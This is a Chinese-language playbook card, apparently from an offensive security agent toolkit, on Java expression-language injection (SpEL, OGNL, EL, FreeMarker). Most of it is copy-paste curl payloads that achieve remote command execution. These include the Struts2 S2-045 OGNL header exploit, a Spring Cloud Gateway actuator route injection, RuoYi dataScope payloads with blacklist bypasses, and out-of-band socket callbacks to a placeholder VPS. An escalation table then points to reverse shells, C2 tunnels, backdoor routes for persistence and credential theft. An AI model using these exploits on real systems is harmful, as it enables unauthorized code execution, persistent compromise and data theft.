---
name: expression-language
aliases: ["参数里${}能执行吗", "OGNL报错怎么利用", "报错带spel异常怎么打"]
description: >-
  输入被拼进 Java 表达式解析器时用这张。触发：`${...}` / `#{...}` / `%{...}` / `*{...}` 出现在参数或
  Header、Struts2 的 `%{}`、Spring 的 `@Value`/`parseExpression`、若依 `params[dataScope]`、
  Spring Cloud Gateway actuator 路由值、报错含 `SpelEvaluationException` / `ognl.OgnlException` /
  `javax.el.ELException` / `ELException`。产出：语境判定（SpEL / OGNL / EL / FreeMarker）+ 一条走到命令执行的表达式。
group: inject
chain_stage: ④ 注入面·拿数据与执行
absorbed:
  - expression-language-injection（SpEL/OGNL/EL 三语境判别、RCE 写法、Spring Gateway 与 Struts2 实例）
version: 1.0.0
---

# 表达式语言注入（SpEL / OGNL / EL / FreeMarker）

## 一、触发信号

- 语法探测：`${7*7}` 回 `49`、`#{7*7}` 回 `49`、`%{7*7}` 回 `49`、`*{7*7}` 回 `49`、`T(java.lang.Runtime)` 有反应。
- 参数位：`name` `expr` `expression` `rule` `filter` `condition` `formula` `spel` `path` `uri` `route` `params[xxx]`、排序/过滤/报表条件、规则引擎、定时任务 cron 表达式。
- 框架位：Struts2（OGNL，`%{}`、`Content-Type`、`redirect:`）、Spring（SpEL，`@Value`、`SpelExpressionParser`、`Gateway` 的 `filters[].args`）、Thymeleaf/JSP（EL，`${}`、`[[${}]]`）、Freemarker（`${}` + `?new`）。
- 报错指纹：`org.springframework.expression.spel.SpelEvaluationException`、`SpelParseException`、`ognl.OgnlException`、`ognl.MethodFailedException`、`javax.el.ELException`、`javax.el.PropertyNotFoundException`、`freemarker.core.InvalidReferenceException`。
- 行为：`${7*7}` 回 49 但 `#{7*7}` 原样 → 单一解析器；两者都回 → 模板引擎（转 `ssti`）。

## 二、判据（四档）

| 档 | 门槛 | 记什么 |
|---|---|---|
| `confirmed` | ① 表达式求值到系统层：`T(java.lang.Runtime).getRuntime().exec(...)` 的回显含 `uid=`；② 时间：`T(java.lang.Thread).sleep(5000)` 三次 ≥ 基线+4.5 s 且 `sleep(0)` 不延；③ OOB：`T(java.net.Socket)` 连 `<VPS>` 端口成功，或命令侧 `nslookup` 在 `<COLLAB>` 上有记录 | 语境判定结果 + 表达式原文 + 回显/record |
| `unverified` | 只有算术回显（`${7*7}`→49）：证明是表达式语境，没证明能到系统；或报 `SpelEvaluationException`（解析器确认，写法/权限不对） | 记语境与拦点 |
| `hint` | `${}` 造成 500 但无解析器栈；`%{}` 与 `${}` 只有一个有反应（语境未定） | 只进台账 |
| `false-positive` | `${7*7}` 原样输出（不是表达式语境）；`49` 来自前端计算；打的是已修补的 Gateway（SpEL 被 Sanitizer 过滤且任何表达式都 400） | 记排除原因 |

**语境必须先定**：SpEL 有 `T()`，OGNL 有 `@class@method`，EL 只有方法调用（`''.getClass()`），FreeMarker 有 `?new()`。四个语法混着打只会拿到一堆 500。

## 三、可直接粘贴的命令

### 3.1 语境判别（一轮全打，矩阵出来再选打法）

```bash
for p in '${7*7}' '#{7*7}' '%{7*7}' '*{7*7}' '[[${7*7}]]' \
         '${T(java.lang.System).getProperty("os.name")}' \
         '@java.lang.System@getProperty("os.name")' \
         "%{''.getClass().forName('java.lang.Runtime')}" \
         '${"freemarker.template.utility.Execute"?new()}'; do
  printf '%-58s ' "$p"
  curl -s -o /tmp/el.out -m 15 --get --data-urlencode "name=$p" '<TARGET>/api/hello' -w '%{http_code} '
  grep -o -E '49|Linux|Windows|class java|freemarker' /tmp/el.out | head -1
done
```

| 探测 | SpEL | OGNL（Struts2） | EL（JSP/Thymeleaf 内联） | FreeMarker |
|---|---|---|---|---|
| `${7*7}` | `49` | `49`（Struts 走 `%{7*7}`） | `49` | `49` |
| `#{7*7}` | `49`（模板内） | 原样 | `49` | 原样 |
| `%{7*7}` | 原样 | `49` | 原样 | 原样 |
| `T(java.lang.Runtime)` | **支持** | 报错（要 `@`） | 报错 | 报错 |
| `@java.lang.Runtime@getRuntime()` | 报错 | **支持** | 报错 | 报错 |
| `''.getClass()` | 支持 | 支持 | EL 3.0+ 支持 | 报错 |
| `?new()` | 报错 | 报错 | 报错 | **支持** |
| `[[${7*7}]]` | 原样 | 原样 | **`49`** | 原样 |

### 3.2 SpEL（Spring / 若依 / Spring Cloud Gateway）

```bash
# 基础求值
curl -s -m 20 --get --data-urlencode 'name=${7*7}' '<TARGET>/api/hello'
# 命令执行（JDK9+ 单参 exec 不拆词，必须 String[] 形式）
curl -s -m 20 --get --data-urlencode 'name=${T(java.lang.Runtime).getRuntime().exec(new String[]{"/bin/sh","-c","id"})}' '<TARGET>/api/hello'
# 读回显（Spring 环境里最稳）
curl -s -m 20 --get --data-urlencode 'name=${new String(T(org.springframework.util.StreamUtils).copyToByteArray(T(java.lang.Runtime).getRuntime().exec(new String[]{"/bin/sh","-c","id"}).getInputStream()))}' '<TARGET>/api/hello'
# ProcessBuilder 版（exec 被拦时）
curl -s -m 20 --get --data-urlencode 'name=${new java.util.Scanner(new java.lang.ProcessBuilder(new String[]{"id"}).start().getInputStream()).useDelimiter("\\A").next()}' '<TARGET>/api/hello'
# 时间盲
curl -s -o /dev/null -m 40 -w 'spel_s5 %{time_total}\n' --get --data-urlencode 'name=${T(java.lang.Thread).sleep(5000)}' '<TARGET>/api/hello'
curl -s -o /dev/null -m 40 -w 'spel_s0 %{time_total}\n' --get --data-urlencode 'name=${T(java.lang.Thread).sleep(0)}' '<TARGET>/api/hello'
# 带外（sleep 被 SecurityManager 拦时）
curl -s -m 25 --get --data-urlencode 'name=${T(java.net.Socket).newInstance("java.net.Socket")}' '<TARGET>/api/hello'
curl -s -m 25 --get --data-urlencode 'name=${new java.net.Socket("<VPS>",9001)}' '<TARGET>/api/hello'
# Spring Cloud Gateway actuator（CVE-2022-22947 一类）
curl -s -X POST '<TARGET>/actuator/gateway/routes/pwn' -H 'Content-Type: application/json' -d '{
 "id":"pwn","filters":[{"name":"AddResponseHeader","args":{"name":"Result","value":"#{new String(T(org.springframework.util.StreamUtils).copyToByteArray(T(java.lang.Runtime).getRuntime().exec(new String[]{\"id\"}).getInputStream()))}"}}],
 "uri":"http://example.com","predicates":[{"name":"Path","args":{"pattern":"/pwn"}}]}'
curl -s -X POST '<TARGET>/actuator/gateway/refresh'
curl -s -i -m 20 '<TARGET>/pwn' | grep -i '^Result'
# 清理（必须做）
curl -s -X DELETE '<TARGET>/actuator/gateway/routes/pwn'; curl -s -X POST '<TARGET>/actuator/gateway/refresh'
```

### 3.3 OGNL（Struts2 家族）

```bash
# 探测
curl -s -m 15 --get --data-urlencode '%{(7*7)}' '<TARGET>/search'
curl -s -m 15 --get --data-urlencode '%{@java.lang.System@getProperty("os.name")}' '<TARGET>/search'
# S2-045：Content-Type 里直接放 OGNL（改 #cmd 即可）
curl -s -m 25 '<TARGET>/' -H 'Content-Type: %{(#_="multipart/form-data").(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#_memberAccess?(#_memberAccess=#dm):((#container=#context["com.opensymphony.xwork2.ActionContext.container"]).(#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class)).(#ognlUtil.getExcludedPackageNames().clear()).(#ognlUtil.getExcludedClasses().clear()).(#context.setMemberAccess(#dm)))).(#cmd="id").(#iswin=(@java.lang.System@getProperty("os.name").toLowerCase().contains("win"))).(#cmds=(#iswin?{"cmd","/c",#cmd}:{"/bin/sh","-c",#cmd})).(#p=new java.lang.ProcessBuilder(#cmds)).(#p.redirectErrorStream(true)).(#process=#p.start()).(#ros=(@org.apache.struts2.ServletActionContext@getResponse().getOutputStream())).(@org.apache.commons.io.IOUtils@copy(#process.getInputStream(),#ros)).(#ros.flush())}'
# S2-016/032 的 redirect/action 参数
curl -s -m 20 --get --data-urlencode 'redirect:${%23a%3d(new java.lang.ProcessBuilder("id")).start()}' '<TARGET>/index.action'
# 时间盲 OGNL
curl -s -o /dev/null -m 40 -w 'ognl_s5 %{time_total}\n' --get --data-urlencode '%{(#a=@java.lang.Thread@sleep(5000))}' '<TARGET>/search'
# 2.5+ 版本 excludedPackageNames 限制下换类
curl -s -m 20 --get --data-urlencode '%{(new java.lang.ProcessBuilder("id")).start()}' '<TARGET>/search'
curl -s -m 20 --get --data-urlencode '%{(#c=@java.lang.Class@forName("java.lang.Runtime")).(#m=#c.getMethod("getRuntime")).(#r=#m.invoke(null))}' '<TARGET>/search'
```

### 3.4 JSP EL / Thymeleaf 内联

```bash
# EL 3.0 方法调用（无 T()）
curl -s -m 20 --get --data-urlencode "name=\${''.getClass().forName('java.lang.Runtime').getMethod('getRuntime').invoke(null).exec('id')}" '<TARGET>/api/x'
# Thymeleaf 内联 + Spring 方言（有 T()）
curl -s -m 20 --get --data-urlencode 'name=[[${T(java.lang.Runtime).getRuntime().exec(new String[]{"id"})}]]' '<TARGET>/api/x'
# 直接读回显
curl -s -m 20 --get --data-urlencode 'name=[[${new String(T(org.springframework.util.StreamUtils).copyToByteArray(T(java.lang.Runtime).getRuntime().exec(new String[]{"id"}).getInputStream()))}]]' '<TARGET>/api/x'
```

### 3.5 FreeMarker 表达式（非模板文件的 `?new`）

```bash
curl -s -m 20 --get --data-urlencode 'name=${"freemarker.template.utility.Execute"?new()("id")}' '<TARGET>/api/x'
curl -s -m 20 --get --data-urlencode 'name=${"freemarker.template.utility.ObjectConstructor"?new()("java.lang.ProcessBuilder","id").start()}' '<TARGET>/api/x'
curl -s -o /dev/null -m 40 -w 'fm_s5 %{time_total}\n' --get --data-urlencode 'name=${"freemarker.template.utility.Execute"?new()("sleep 5")}' '<TARGET>/api/x'
```

### 3.6 若依（RuoYi）一类 `params[dataScope]` 注入

```bash
# 排序/数据范围参数被拼进 ${} → 直接 SpEL
curl -s -m 20 --get --data-urlencode "params[dataScope]=\${T(java.lang.Runtime).getRuntime().exec(new String[]{'id'})}" '<TARGET>/system/user/list'
curl -s -m 20 --get --data-urlencode "params[dataScope]=\${T(java.lang.Thread).sleep(5000)}" -o /dev/null -w '%{time_total}\n' '<TARGET>/system/user/list'
# 常见变体：黑名单绕过用字符串拼接
curl -s -m 20 --get --data-urlencode "params[dataScope]=\${T(String).forName('java.lang.Run'+'time').getRuntime().exec(new String[]{'id'})}" '<TARGET>/system/user/list'
```

## 四、升级路径

| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| 命令回显 | 反连 + 通道 | `shell-handler` → `tunnel-c2` |
| 只能时间盲 | 用 `Socket` / 命令侧 DNS 转带外 | `oob-verify` |
| Gateway 可写路由 | 后门路由（长期驻留） | `postexp/persistence` |
| OGNL 能读 ActionContext | 读 session、Action 里的凭据 | `postexp/host-post-exploit` |
| 只回 49 | 转 `vuln-scan` 记 `unverified` | — |
| 表达式在模板文件里（`.ftl`/`.html`） | 改模板落马 | `webshell-toolkit` |

## 五、常见假阴性

1. **只打 `${7*7}` 就下"是 SpEL"的结论**：EL 和 FreeMarker 都回 49；必须用 `T()` vs `@...@` vs `?new()` 三条区分。
2. **`${}` 被上层框架先吃掉**：URL 里 `${` 可能被占位符/网关解析，页面看不到结果；用 `%24%7B` 编码再打一次。
3. **`exec('id')` 失败就判不可 RCE**：JDK9+ 单字符串不拆词，带空格的命令必然失败；改 `exec(new String[]{"/bin/sh","-c","id"})`。
4. **`Thread.sleep` 被 SecurityManager 拦就放弃**：异常被吞、页面 200，看起来像没反应；换 `new java.net.Socket("<VPS>",9001)` 看监听侧有没有连接。
5. **Gateway 已打补丁就整站判死**：被过滤的是那一条路由；其它 `@Value`、`spring.cloud.function`、定时任务表达式、报表规则引擎往往没修。
6. **OGNL 只打 `_memberAccess` 模板**：Struts 2.5+ 把 `java.lang.Runtime` 丢进 `excludedPackageNames`，那个模板会失败，但 `new java.lang.ProcessBuilder(...)`、`@java.lang.Class@forName` 反射路径仍可用。
7. **把 49 当 confirmed**：算术回显只证明"值被求值"，不是命令执行；报告里只能记 `unverified`。

## 六、清理与留痕

- 删掉加的 actuator 路由：`DELETE /actuator/gateway/routes/pwn` + `POST /actuator/gateway/refresh`，然后请求一次确认 404。
- 还原被改的配置/规则（规则引擎表达式、cron、过滤器参数），逐条 diff 后再提交。
- 停 `<VPS>` 上的监听（`nc -lvvp 9001`）与 `interactsh`；删 `/tmp/el.out`。
- 留痕 `runs/<ts>-expr-<host>.md`：语境判定矩阵（哪个语法命中）、表达式原文、回显或时间数值、`<COLLAB>`/`<VPS>` 记录、清理动作与验证结果。

## 七、与相邻卡的分工

模板引擎（Jinja2/Twig/FreeMarker 模板文件、`{{ }}`、模板名/视图名注入）归 `ssti`；本卡只管 **Java 侧表达式语境**（SpEL/OGNL/EL）以及 Struts2、Gateway、若依这类"参数进解析器"的场景；反序列化触发的执行归 `deserialization-java`；纯 shell 拼接归 `command-injection`；只判有没有洞归 `vuln-scan`。
